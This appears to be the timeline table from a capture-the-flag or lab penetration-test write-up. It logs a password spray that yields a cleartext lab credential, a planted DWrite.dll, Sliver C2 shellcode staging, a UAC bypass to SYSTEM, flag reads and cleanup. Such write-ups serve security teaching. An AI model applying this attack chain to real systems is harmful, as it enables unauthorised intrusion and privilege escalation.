| 04:10 | `RDCMan.exe` downloaded and statically analyzed |
| 04:11 | Password spray success: `jade.moreno:Winter2026`; confirmed `IT` share `READ,WRITE` |
| 04:16 | Sliver mTLS shellcode generated (`shellcode.bin`, 16,293,984 bytes) |
| 04:18:01 | `DWrite.dll` planted in `C:\IT` as `jade.moreno` |
| 04:18:49 | Target fetched `/stager.exe`; 04:18:52 fetched `/shellcode.bin` — first attempt crashed |
| 04:20:49 | Diagnostic stager run; beacons reached `/diag/pre_exec`, confirming crash during shellcode execution |
| ~04:21 | Stager rebuilt to use `PAGE_EXECUTE_READWRITE` |
| 04:22:49 | Rebuilt `/stager.exe` fetched by target; 04:22:50 `/shellcode.bin` fetched |
| 04:22:56 | Sliver session `877eb41f` established as `lewis.hopkins` (`wupdate.exe` PID 4492) |
| ~04:23 | User flag read from `C:\Users\lewis.hopkins\Desktop\user.txt` |
| ~04:25–04:27 | Local enumeration; Sliver `getsystem` denied; `SspiUacBypass` BOF run; SYSTEM session `4efd1908` (`sspi_payload.exe` PID 5716); root flag read |
| 04:27:52 | Clean `enum_services.nmap` scan recording final open ports |
| 04:28–04:32 | Cleanup: processes killed, artifacts deleted, sessions terminated, services stopped |
